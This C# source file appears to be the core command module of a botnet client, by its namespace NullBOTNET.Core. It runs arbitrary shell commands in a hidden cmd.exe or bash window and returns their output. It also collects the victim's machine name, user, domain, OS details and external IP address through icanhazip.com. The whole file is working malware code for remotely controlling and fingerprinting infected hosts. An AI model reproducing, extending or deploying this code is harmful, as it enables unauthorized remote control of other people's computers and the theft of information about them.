using System;
using System.Diagnostics;
using System.Text;
using System.Runtime.InteropServices;

namespace NullBOTNET.Core
{
    public static class CommandProcessor
    {
        /// <summary>
        /// </summary>
        /// <param name="command"></param>
        /// <returns></returns>
        public static string ExecuteShellCommand(string command)
        {
            try
            {
                string shell = RuntimeInformation.IsOSPlatform(OSPlatform.Windows) ? "cmd.exe" : "/bin/bash";
                string shellArg = RuntimeInformation.IsOSPlatform(OSPlatform.Windows) ? "/c" : "-c";

                using (Process process = new Process())
                {
                    process.StartInfo.FileName = shell;
                    process.StartInfo.Arguments = $"{shellArg} \"{command}\"";
                    process.StartInfo.RedirectStandardOutput = true;
                    process.StartInfo.RedirectStandardError = true;
                    process.StartInfo.UseShellExecute = false;
                    process.StartInfo.CreateNoWindow = true;

                    process.Start();

                    string output = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();

                    process.WaitForExit();

                    if (!string.IsNullOrEmpty(error))
                    {
                        return $"ERROR: {error}";
                    }
                    return output;
                }
            }
            catch (Exception ex)
            {
                return $"EXCEPTION during command execution: {ex.Message}";
            }
        }

        /// <summary>
        /// </summary>
        /// <returns></returns>
        public static string GetSystemInfo()
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine("--- System Information ---");
            sb.AppendLine($"Machine Name: {Environment.MachineName}");
            sb.AppendLine($"User Name: {Environment.UserName}");
            sb.AppendLine($"OS Version: {Environment.OSVersion}");
            sb.AppendLine($"Processor Count: {Environment.ProcessorCount}");
            sb.AppendLine($"Current Directory: {Environment.CurrentDirectory}");
            sb.AppendLine($"Is 64-bit OS: {Environment.Is64BitOperatingSystem}");
            sb.AppendLine($"Is 64-bit Process: {Environment.Is64BitProcess}");
            sb.AppendLine($"CLR Version: {Environment.Version}");
            sb.AppendLine($"Domain Name: {Environment.UserDomainName}");
            sb.AppendLine($"System Drive: {Environment.GetEnvironmentVariable("SystemDrive")}");

            try
            {
                using (System.Net.WebClient client = new System.Net.WebClient())
                {
                    string externalIp = client.DownloadString("http://icanhazip.com").Trim();
                    sb.AppendLine($"External IP: {externalIp}");
                }
            }
            catch { sb.AppendLine("External IP: Could not retrieve."); }

            sb.AppendLine("--------------------------");
            return sb.ToString();
        }
    }
}